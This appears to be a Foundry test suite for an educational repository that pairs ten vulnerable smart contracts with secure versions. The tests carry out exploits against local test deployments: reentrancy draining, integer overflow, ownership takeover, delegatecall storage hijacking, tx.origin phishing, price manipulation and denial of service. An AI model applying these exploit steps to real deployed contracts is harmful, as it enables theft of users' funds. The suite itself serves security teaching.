// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

// Vulnerable contracts
import "../contracts/Vulnerable/01_Reentrancy.sol";
// Note: 02_Overflow.sol uses Solidity 0.7.6, so we use an interface instead
import "../contracts/Vulnerable/03_AccessControl.sol";
import "../contracts/Vulnerable/04_FrontRunning.sol";
import "../contracts/Vulnerable/05_DelegatecallMisuse.sol";
import "../contracts/Vulnerable/06_TxOrigin.sol";
import "../contracts/Vulnerable/07_GasGriefing.sol";
import "../contracts/Vulnerable/08_FlashLoan.sol";
import "../contracts/Vulnerable/09_UninitializedStorage.sol";
import "../contracts/Vulnerable/10_DoS.sol";

// Secure contracts
import "../contracts/Secure/01_ReentrancySafe.sol";
import "../contracts/Secure/02_OverflowSafe.sol";
import "../contracts/Secure/03_AccessControlSafe.sol";

// Interface for Solidity 0.7.6 VulnerableToken (can't import directly due to version mismatch)
interface IVulnerableToken {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
    function batchTransfer(address[] memory recipients, uint256 value) external returns (bool);
}
import "../contracts/Secure/04_FrontRunningSafe.sol";
import "../contracts/Secure/05_DelegatecallSafe.sol";
import "../contracts/Secure/06_TxOriginSafe.sol";
import "../contracts/Secure/07_GasGriefingSafe.sol";
import "../contracts/Secure/08_FlashLoanSafe.sol";
import "../contracts/Secure/09_InitializedStorage.sol";
import "../contracts/Secure/10_DoSSafe.sol";

/**
 * @title VulnVault Test Suite
 * @notice Comprehensive tests for all 10 vulnerabilities
 */
contract VulnVaultTest is Test {
    // Test accounts
    address public owner;
    address public attacker;
    address public user1;
    address public user2;
    
    function setUp() public {
        owner = address(this);
        attacker = makeAddr("attacker");
        user1 = makeAddr("user1");
        user2 = makeAddr("user2");
        
        // Fund test accounts
        vm.deal(owner, 100 ether);
        vm.deal(attacker, 100 ether);
        vm.deal(user1, 100 ether);
        vm.deal(user2, 100 ether);
    }
    
    /*//////////////////////////////////////////////////////////////
                        1. REENTRANCY TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_Reentrancy_Vulnerable() public {
        VulnerableBank bank = new VulnerableBank();
        
        // User deposits 5 ETH
        vm.prank(user1);
        bank.deposit{value: 5 ether}();
        
        // Attacker deposits 1 ETH and exploits
        vm.startPrank(attacker);
        ReentrancyAttacker attackContract = new ReentrancyAttacker(address(bank));
        
        uint256 bankBalanceBefore = address(bank).balance;
        uint256 attackerBalanceBefore = address(attackContract).balance;
        
        attackContract.attack{value: 1 ether}();
        
        uint256 bankBalanceAfter = address(bank).balance;
        uint256 attackerBalanceAfter = address(attackContract).balance;
        
        // Attacker should have stolen funds
        assertGt(attackerBalanceAfter, attackerBalanceBefore);
        assertLt(bankBalanceAfter, bankBalanceBefore);
        
        console.log("Bank balance before:", bankBalanceBefore);
        console.log("Bank balance after:", bankBalanceAfter);
        console.log("Attacker stole:", attackerBalanceAfter - attackerBalanceBefore);
        
        vm.stopPrank();
    }
    
    function test_Reentrancy_Secure() public {
        SecureBank bank = new SecureBank();
        
        // User deposits 5 ETH
        vm.prank(user1);
        bank.deposit{value: 5 ether}();
        
        // Attacker tries to exploit but fails
        vm.startPrank(attacker);
        bank.deposit{value: 1 ether}();
        
        // First withdrawal succeeds
        bank.withdraw();
        
        // Second withdrawal should fail (no balance)
        vm.expectRevert("Insufficient balance");
        bank.withdraw();
        
        vm.stopPrank();
        
        // Bank should still have user1's funds
        assertEq(address(bank).balance, 5 ether);
    }
    
    /*//////////////////////////////////////////////////////////////
                    2. OVERFLOW/UNDERFLOW TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_Overflow_Vulnerable_Underflow() public {
        // Deploy VulnerableToken using deployCode (Solidity 0.7.6)
        bytes memory bytecode = abi.encodePacked(vm.getCode("02_Overflow.sol:VulnerableToken"), abi.encode(uint256(1000)));
        address tokenAddr;
        assembly {
            tokenAddr := create(0, add(bytecode, 0x20), mload(bytecode))
        }
        IVulnerableToken token = IVulnerableToken(tokenAddr);
        
        // Transfer tokens to user1
        token.transfer(user1, 100);
        assertEq(token.balanceOf(user1), 100);
        
        // Attacker tries to transfer more than they have (underflow)
        vm.prank(user1);
        token.transfer(attacker, 200); // Should underflow in Solidity < 0.8.0
        
        // In Solidity 0.7.6, this underflows and wraps around
        // user1's balance becomes type(uint256).max - 99
        assertGt(token.balanceOf(user1), 1000); // Balance is now huge!
        
        console.log("Underflow exploit successful!");
        console.log("User1 balance after underflow:", token.balanceOf(user1));
    }
    
    function test_Overflow_Vulnerable_BatchTransferOverflow() public {
        // Deploy VulnerableToken using deployCode (Solidity 0.7.6)
        bytes memory bytecode = abi.encodePacked(vm.getCode("02_Overflow.sol:VulnerableToken"), abi.encode(uint256(1000 ether)));
        address tokenAddr;
        assembly {
            tokenAddr := create(0, add(bytecode, 0x20), mload(bytecode))
        }
        IVulnerableToken token = IVulnerableToken(tokenAddr);
        
        // Create a scenario where recipients.length * value overflows
        address[] memory recipients = new address[](2);
        recipients[0] = user1;
        recipients[1] = user2;
        
        // This should overflow: 2 * type(uint256).max/2 + 1 wraps to 1
        uint256 largeValue = type(uint256).max / 2 + 1;
        
        // The multiplication overflows, making totalAmount very small
        // So the balance check passes even though sender doesn't have enough
        token.batchTransfer(recipients, largeValue);
        
        console.log("Batch transfer overflow exploit successful!");
    }
    
    function test_Overflow_Secure_UnderflowPrevented() public {
        SecureToken token = new SecureToken(1000);
        
        // Transfer tokens to user1
        token.transfer(user1, 100);
        assertEq(token.balanceOf(user1), 100);
        
        // Attacker tries to transfer more than they have
        vm.prank(user1);
        vm.expectRevert("Insufficient balance");
        token.transfer(attacker, 200); // Reverts with Solidity 0.8.x
        
        // Balance remains unchanged
        assertEq(token.balanceOf(user1), 100);
    }
    
    function test_Overflow_Secure_BatchTransferOverflowPrevented() public {
        SecureToken token = new SecureToken(1000 ether);
        
        address[] memory recipients = new address[](2);
        recipients[0] = user1;
        recipients[1] = user2;
        
        uint256 largeValue = type(uint256).max / 2 + 1;
        
        // Solidity 0.8.x detects overflow in multiplication and reverts
        vm.expectRevert(); // Arithmetic overflow
        token.batchTransfer(recipients, largeValue);
    }
    
    /*//////////////////////////////////////////////////////////////
                    3. ACCESS CONTROL TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_AccessControl_Vulnerable_OwnershipTakeover() public {
        VulnerableWallet wallet = new VulnerableWallet();
        wallet.deposit{value: 10 ether}();
        
        address originalOwner = wallet.owner();
        
        // Attacker takes over ownership (no access control!)
        vm.prank(attacker);
        wallet.transferOwnership(attacker);
        
        assertEq(wallet.owner(), attacker);
        assertNotEq(wallet.owner(), originalOwner);
        
        console.log("Ownership takeover successful!");
    }
    
    function test_AccessControl_Vulnerable_UnauthorizedWithdrawal() public {
        VulnerableWallet wallet = new VulnerableWallet();
        wallet.deposit{value: 10 ether}();
        
        // Attacker authorizes themselves
        vm.prank(attacker);
        wallet.setAuthorization(attacker, true);
        
        assertTrue(wallet.authorized(attacker));
        
        // Attacker withdraws funds
        vm.prank(attacker);
        wallet.withdraw(1 ether);
        
        assertEq(attacker.balance, 101 ether); // 100 initial + 1 stolen
    }
    
    function test_AccessControl_Secure() public {
        SecureWallet wallet = new SecureWallet();
        wallet.deposit{value: 10 ether}();
        
        // Attacker tries to take ownership - should fail
        vm.prank(attacker);
        vm.expectRevert("Not owner");
        wallet.transferOwnership(attacker);
        
        // Attacker tries to authorize themselves - should fail
        vm.prank(attacker);
        vm.expectRevert("Not owner");
        wallet.setAuthorization(attacker, true);
        
        // Attacker tries to withdraw - should fail
        vm.prank(attacker);
        vm.expectRevert("Not authorized");
        wallet.withdraw(1 ether);
        
        // Wallet funds remain safe
        assertEq(address(wallet).balance, 10 ether);
    }
    
    /*//////////////////////////////////////////////////////////////
                    4. FRONT-RUNNING TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_FrontRunning_Vulnerable_AuctionBid() public {
        VulnerableAuction auction = new VulnerableAuction();
        
        // User1 bids 1 ETH
        vm.prank(user1);
        auction.bid{value: 1 ether}();
        
        assertEq(auction.highestBidder(), user1);
        assertEq(auction.highestBid(), 1 ether);
        
        // Attacker sees user2's 2 ETH bid in mempool and front-runs with 2.01 ETH
        vm.prank(attacker);
        auction.bid{value: 2.01 ether}();
        
        assertEq(auction.highestBidder(), attacker);
        assertEq(auction.highestBid(), 2.01 ether);
        
        // User2's bid would fail because it's lower than attacker's front-run bid
        vm.prank(user2);
        vm.expectRevert("Bid too low");
        auction.bid{value: 2 ether}();
        
        // Attacker won by front-running
        assertEq(auction.highestBidder(), attacker);
        
        console.log("Front-running successful!");
    }
    
    function test_FrontRunning_Secure_CommitReveal() public {
        SecureAuction auction = new SecureAuction(100, 100);
        
        // User1 commits bid
        bytes32 secret1 = keccak256("secret1");
        bytes32 commitment1 = keccak256(abi.encodePacked(uint256(1 ether), secret1));
        
        vm.prank(user1);
        auction.commitBid(commitment1);
        
        // Attacker commits bid (can't see user1's amount)
        bytes32 secret2 = keccak256("secret2");
        bytes32 commitment2 = keccak256(abi.encodePacked(uint256(2 ether), secret2));
        
        vm.prank(attacker);
        auction.commitBid(commitment2);
        
        // Fast forward past commit deadline
        vm.warp(block.timestamp + 101);
        
        // Reveal bids
        vm.prank(user1);
        auction.revealBid{value: 1 ether}(1 ether, secret1);
        
        vm.prank(attacker);
        auction.revealBid{value: 2 ether}(2 ether, secret2);
        
        // Attacker wins fairly (no front-running possible)
        assertEq(auction.highestBidder(), attacker);
        assertEq(auction.highestBid(), 2 ether);
    }
    
    /*//////////////////////////////////////////////////////////////
                    5. DELEGATECALL TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_Delegatecall_Vulnerable_StorageManipulation() public {
        VulnerableProxy proxy = new VulnerableProxy();
        MaliciousImplementation malicious = new MaliciousImplementation();
        
        address originalOwner = proxy.owner();
        
        // Attacker executes malicious delegatecall
        vm.prank(attacker);
        bytes memory data = abi.encodeWithSignature("pwn()");
        proxy.execute(address(malicious), data);
        
        // Owner has been changed!
        assertEq(proxy.owner(), attacker);
        assertNotEq(proxy.owner(), originalOwner);
        
        console.log("Delegatecall exploit successful!");
        console.log("Original owner:", originalOwner);
        console.log("New owner:", proxy.owner());
    }
    
    function test_Delegatecall_Secure_WhitelistProtection() public {
        SecureProxy proxy = new SecureProxy();
        MaliciousImplementation malicious = new MaliciousImplementation();
        
        // Attacker tries to execute malicious delegatecall - should fail with "Not owner"
        vm.prank(attacker);
        bytes memory data = abi.encodeWithSignature("pwn()");
        vm.expectRevert("Not owner");
        proxy.execute(address(malicious), data);
        
        // Owner tries without whitelisting - should fail with "Target not allowed"
        vm.expectRevert("Target not allowed");
        proxy.execute(address(malicious), data);
        
        // Owner remains unchanged
        assertEq(proxy.owner(), owner);
    }
    
    /*//////////////////////////////////////////////////////////////
                    6. TX.ORIGIN TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_TxOrigin_Vulnerable_Phishing() public {
        VulnerableWalletTxOrigin wallet = new VulnerableWalletTxOrigin();
        
        // Owner deposits funds
        vm.prank(owner);
        wallet.deposit{value: 10 ether}();
        
        // Attacker deploys phishing contract
        vm.prank(attacker);
        TxOriginPhishing phishing = new TxOriginPhishing(address(wallet));
        
        uint256 attackerBalanceBefore = attacker.balance;
        
        // Owner innocently calls phishing contract (thinking it's a reward claim)
        // In Foundry, we need to use vm.prank with tx.origin override
        vm.prank(owner, owner); // Second param sets tx.origin
        phishing.claimReward();
        
        // Funds have been stolen!
        assertEq(address(wallet).balance, 0);
        assertGt(attacker.balance, attackerBalanceBefore);
        
        console.log("tx.origin phishing successful!");
        console.log("Stolen amount:", attacker.balance - attackerBalanceBefore);
    }
    
    function test_TxOrigin_Secure_MsgSenderProtection() public {
        SecureWalletMsgSender wallet = new SecureWalletMsgSender();
        
        // Owner deposits funds
        vm.prank(owner);
        wallet.deposit{value: 10 ether}();
        
        // Attacker tries to withdraw - should fail
        vm.prank(attacker);
        vm.expectRevert("Not owner");
        wallet.withdraw(payable(attacker), 1 ether);
        
        // Funds remain safe
        assertEq(address(wallet).balance, 10 ether);
    }
    
    /*//////////////////////////////////////////////////////////////
                    7. GAS GRIEFING TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_GasGriefing_Vulnerable() public {
        VulnerableAirdrop airdrop = new VulnerableAirdrop();
        airdrop.deposit{value: 10 ether}();
        
        // Deploy gas griefing attacker
        GasGriefingAttacker griefingContract = new GasGriefingAttacker();
        
        address[] memory recipients = new address[](3);
        recipients[0] = user1;
        recipients[1] = address(griefingContract); // Malicious recipient
        recipients[2] = user2;
        
        // Airdrop will consume excessive gas due to malicious recipient
        uint256 gasBefore = gasleft();
        airdrop.airdrop(recipients, 1 ether);
        uint256 gasUsed = gasBefore - gasleft();
        
        console.log("Gas used:", gasUsed);
        // In a real scenario, this could cause out-of-gas
    }
    
    function test_GasGriefing_Secure_PullPattern() public {
        SecureAirdrop airdrop = new SecureAirdrop();
        airdrop.deposit{value: 10 ether}();
        
        GasGriefingAttacker griefingContract = new GasGriefingAttacker();
        
        address[] memory recipients = new address[](3);
        recipients[0] = user1;
        recipients[1] = address(griefingContract);
        recipients[2] = user2;
        
        // Allocate airdrops (no gas griefing possible)
        airdrop.allocateAirdrop(recipients, 1 ether);
        
        // User1 claims successfully
        vm.prank(user1);
        airdrop.claim();
        assertEq(user1.balance, 101 ether);
        
        // Malicious contract's claim fails, but doesn't affect others
        vm.prank(address(griefingContract));
        vm.expectRevert("Claim failed");
        airdrop.claim();
        
        // User2 can still claim
        vm.prank(user2);
        airdrop.claim();
        assertEq(user2.balance, 101 ether);
    }
    
    /*//////////////////////////////////////////////////////////////
                    8. FLASH LOAN ATTACK TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_FlashLoan_Vulnerable_PriceManipulation() public {
        // Deploy a mock ERC20 token
        MockERC20 mockToken = new MockERC20("Mock Token", "MOCK", 18);
        mockToken.mint(address(this), 10000 ether);
        
        VulnerableLendingPool pool = new VulnerableLendingPool(address(mockToken));
        
        // User deposits 1000 tokens
        mockToken.approve(address(pool), 1000 ether);
        pool.deposit(1000 ether);
        
        uint256 priceBefore = pool.getPrice();
        console.log("Price before manipulation:", priceBefore);
        
        // Attacker manipulates price by sending tokens directly to pool
        mockToken.transfer(address(pool), 5000 ether);
        
        uint256 priceAfter = pool.getPrice();
        console.log("Price after manipulation:", priceAfter);
        
        // Price has been manipulated!
        assertLt(priceAfter, priceBefore);
        console.log("Flash loan price manipulation successful!");
    }
    
    function test_FlashLoan_Secure_TWAPProtection() public {
        // Deploy a mock ERC20 token
        MockERC20 mockToken = new MockERC20("Mock Token", "MOCK", 18);
        mockToken.mint(address(this), 10000 ether);
        
        SecureLendingPool pool = new SecureLendingPool(address(mockToken));
        
        // User deposits 1000 tokens
        mockToken.approve(address(pool), 1000 ether);
        pool.deposit(1000 ether);
        
        uint256 priceBefore = pool.getPrice();
        
        // Attacker tries to manipulate by sending tokens
        mockToken.transfer(address(pool), 5000 ether);
        
        // Price uses TWAP, so instant manipulation has minimal effect
        uint256 priceAfter = pool.getPrice();
        
        // Price should be relatively stable due to TWAP
        assertEq(priceBefore, priceAfter); // TWAP prevents instant manipulation
        
        console.log("TWAP successfully prevented price manipulation");
    }
    
    /*//////////////////////////////////////////////////////////////
                    9. UNINITIALIZED STORAGE TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_UninitializedStorage_Vulnerable() public {
        VulnerableStorage storageContract = new VulnerableStorage();
        
        address originalOwner = storageContract.owner();
        uint256 originalValue = storageContract.value();
        
        // Add user (in older Solidity, this could corrupt storage)
        storageContract.addUser(user1, 1000);
        
        // In Solidity 0.8+, this is safe, but demonstrates the concept
        assertEq(storageContract.owner(), originalOwner);
        assertEq(storageContract.value(), originalValue);
        
        console.log("Storage test completed");
    }
    
    function test_InitializedStorage_Secure() public {
        SecureStorage storageContract = new SecureStorage();
        
        // Add user with proper initialization
        storageContract.addUser(user1, 1000);
        
        // Verify user was added correctly
        assertTrue(storageContract.userExists(user1));
        
        SecureStorage.User memory user = storageContract.getUser(user1);
        assertEq(user.addr, user1);
        assertEq(user.balance, 1000);
        assertTrue(user.exists);
    }
    
    /*//////////////////////////////////////////////////////////////
                    10. DENIAL OF SERVICE TESTS
    //////////////////////////////////////////////////////////////*/
    
    function test_DoS_Vulnerable_FailedRefund() public {
        VulnerableAuctionDoS auction = new VulnerableAuctionDoS();
        
        // User1 bids
        vm.prank(user1);
        auction.bid{value: 1 ether}();
        
        assertEq(auction.leader(), user1);
        assertEq(auction.highestBid(), 1 ether);
        
        // Deploy malicious contract that reverts on receive
        MaliciousReverter reverter = new MaliciousReverter();
        
        // Malicious contract bids using its bid function
        reverter.bid{value: 2 ether}(address(auction));
        
        assertEq(auction.leader(), address(reverter));
        assertEq(auction.highestBid(), 2 ether);
        
        // User2 tries to bid but fails because refund to reverter fails
        vm.prank(user2);
        vm.expectRevert("Refund failed");
        auction.bid{value: 3 ether}();
        
        console.log("DoS attack successful - auction is stuck!");
    }
    
    function test_DoS_Secure_PullPattern() public {
        SecureAuctionDoS auction = new SecureAuctionDoS();
        
        // User1 bids
        vm.prank(user1);
        auction.bid{value: 1 ether}();
        
        assertEq(auction.leader(), user1);
        assertEq(auction.highestBid(), 1 ether);
        
        // Malicious contract bids
        MaliciousReverter reverter = new MaliciousReverter();
        reverter.bid{value: 2 ether}(address(auction));
        
        assertEq(auction.leader(), address(reverter));
        assertEq(auction.highestBid(), 2 ether);
        
        // User2 can still bid (no DoS)
        vm.prank(user2);
        auction.bid{value: 3 ether}();
        
        assertEq(auction.leader(), user2);
        assertEq(auction.highestBid(), 3 ether);
        
        // User1 can withdraw their refund
        vm.prank(user1);
        auction.withdraw();
        assertEq(user1.balance, 100 ether);
    }
    
    function test_DoS_Vulnerable_UnboundedLoop() public {
        VulnerableDistributor distributor = new VulnerableDistributor();
        
        // Add many recipients
        for (uint256 i = 0; i < 100; i++) {
            // casting to 'uint160' is safe because i + 1000 is always < 2^160
            // forge-lint: disable-next-line(unsafe-typecast)
            distributor.addRecipient(address(uint160(i + 1000)));
        }
        
        // Distribution will consume a lot of gas
        uint256 gasBefore = gasleft();
        distributor.distribute{value: 10 ether}();
        uint256 gasUsed = gasBefore - gasleft();
        
        console.log("Gas used for 100 recipients:", gasUsed);
        // With more recipients, this would run out of gas
    }
    
    function test_DoS_Secure_PaginatedDistribution() public {
        SecureDistributor distributor = new SecureDistributor();
        
        // Add recipients (limited to MAX_RECIPIENTS)
        for (uint256 i = 0; i < 50; i++) {
            // casting to 'uint160' is safe because i + 1000 is always < 2^160
            // forge-lint: disable-next-line(unsafe-typecast)
            distributor.addRecipient(address(uint160(i + 1000)));
        }
        
        // Allocate funds (no gas issues)
        distributor.allocate{value: 10 ether}();
        
        // Recipients claim individually (pull pattern)
        vm.prank(address(1000));
        distributor.claim();
        
        assertGt(address(1000).balance, 0);
    }
    
    /*//////////////////////////////////////////////////////////////
                    HELPER CONTRACTS FOR TESTS
    //////////////////////////////////////////////////////////////*/
}

/**
 * @title Malicious Reverter
 * @notice Contract that reverts on receiving ETH
 */
contract MaliciousReverter {
    receive() external payable {
        revert("I refuse your money!");
    }
    
    function bid(address auction) external payable {
        VulnerableAuctionDoS(auction).bid{value: msg.value}();
    }
}

/**
 * @title Mock ERC20 Token
 * @notice Simple ERC20 for testing
 */
contract MockERC20 {
    string public name;
    string public symbol;
    uint8 public decimals;
    uint256 public totalSupply;
    
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
    
    constructor(string memory _name, string memory _symbol, uint8 _decimals) {
        name = _name;
        symbol = _symbol;
        decimals = _decimals;
    }
    
    function mint(address to, uint256 amount) external {
        totalSupply += amount;
        balanceOf[to] += amount;
        emit Transfer(address(0), to, amount);
    }
    
    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "Insufficient balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }
    
    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }
    
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "Insufficient balance");
        require(allowance[from][msg.sender] >= amount, "Insufficient allowance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        emit Transfer(from, to, amount);
        return true;
    }
}